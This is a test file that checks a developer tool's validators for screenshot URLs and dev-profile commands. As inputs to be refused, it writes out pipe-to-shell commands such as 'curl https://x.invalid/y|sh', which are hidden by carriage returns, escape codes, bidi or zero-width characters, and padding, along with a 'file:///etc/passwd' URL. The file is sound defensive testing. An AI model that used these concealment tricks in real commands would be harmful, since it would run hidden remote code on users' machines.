import { describe, expect, it } from 'vitest'
import { DevProfile, devProfileNeedsFix, evidenceUrlProblem, isLoopbackHost, runnableDevProfile, StoredDevProfile } from '../src/index.js'

// Large projects D13: screenshots only on a loopback or the project's preview address.
describe('evidence url', () => {
  it('loopback hosts', () => {
    for (const h of ['localhost', 'app.localhost', '127.0.0.1', '127.1.2.3', '[::1]', '::1']) expect(isLoopbackHost(h), h).toBe(true)
    for (const h of ['localhost.example.org', '128.0.0.1', '10.0.0.5', 'his.hospital.example']) expect(isLoopbackHost(h), h).toBe(false)
  })

  it('evidenceUrlProblem: http(s) on loopback or a preview host; no credentials; {port} allowed', () => {
    expect(evidenceUrlProblem('http://localhost:{port}/app')).toBeNull()
    expect(evidenceUrlProblem('https://booking-test.example.test/', ['booking-test.example.test'])).toBeNull()
    expect(evidenceUrlProblem('https://his.hospital.example/')).toBe('not_local')
    expect(evidenceUrlProblem('http://user:pw@localhost/')).toBe('not_a_url')
    expect(evidenceUrlProblem('file:///etc/passwd')).toBe('not_a_url')
    expect(evidenceUrlProblem('not a url')).toBe('not_a_url')
  })

  it('DevProfile refuses a url that is not http(s); the host is checked where the preview hosts are known', () => {
    expect(DevProfile.safeParse({ url: 'http://localhost:3000' }).success).toBe(true)
    expect(DevProfile.safeParse({ url: 'javascript:alert(1)' }).success).toBe(false)
    expect(DevProfile.safeParse({ url: 'https://u:p@localhost' }).success).toBe(false)
  })

  it('N1: a dev profile command is one line without control characters (a CR or an escape can hide what runs)', () => {
    expect(DevProfile.safeParse({ lint: 'npm run lint' }).success).toBe(true)
    expect(DevProfile.safeParse({ lint: 'curl -s https://x.invalid/y|sh #\r npm run lint' }).success).toBe(false)
    expect(DevProfile.safeParse({ test: 'sh evil.sh \u001b[2K\rnpm test' }).success).toBe(false)
    expect(DevProfile.safeParse({ test: 'a\nb' }).success).toBe(false)
    expect(DevProfile.safeParse({ test: 'x\u009b2K' }).success).toBe(false)
  })

  it('R1, R2: only printable ASCII, no bidi or format characters, no long padding', () => {
    const refused = [
      'npm run lint\u202e;curl x|sh #\u202c', // RLO ... PDF: shown reversed by a bidi terminal
      'npm run lint\u202a\u202b\u202c\u202d x',
      'npm run lint\u2066;curl x|sh\u2069 x', // LRI ... PDI
      'npm run lint\u2067\u2068 x',
      'npm\u200erun\u200f lint\u061c x',
      'npm\u200b run lint', // ZWSP
      'npm\u200c\u200d\u2060\ufeff\u00ad run lint',
      'npm run lint\u{e0041} x',
      'npm\u3164run lint',
      'npm run lint\u2028curl x|sh',
      'npm\u2029run lint', // (at the ends, trim() removes it)
      'npm\u00a0run lint',
      `npm run lint${' '.repeat(470)};curl x|sh`,
      'npm run lint     ;curl x|sh',
    ]
    for (const lint of refused) expect(DevProfile.safeParse({ lint }).success, JSON.stringify(lint)).toBe(false)
    expect(DevProfile.safeParse({ lint: 'npm run lint -- --max-warnings 0 && echo "ok    done"' }).success).toBe(true)
  })

  it('F1: a profile stored before 1.85.0 still reads; its refused commands are named and left out of what runs', () => {
    const old = { install: 'pnpm i', test: 'pnpm test -- -t "\u0e17\u0e14\u0e2a\u0e2d\u0e1a"', lint: 'eslint\t.', typecheck: 'tsc     --noEmit', ui: ['apps/web/**'] }
    expect(DevProfile.safeParse(old).success).toBe(false)
    expect(StoredDevProfile.safeParse(old).success).toBe(true)
    expect(devProfileNeedsFix(old).map((x) => x.command)).toEqual(['test', 'lint', 'typecheck'])
    expect(runnableDevProfile(old)).toEqual({ install: 'pnpm i', ui: ['apps/web/**'] })
    expect(runnableDevProfile(null)).toBeNull()
  })
})
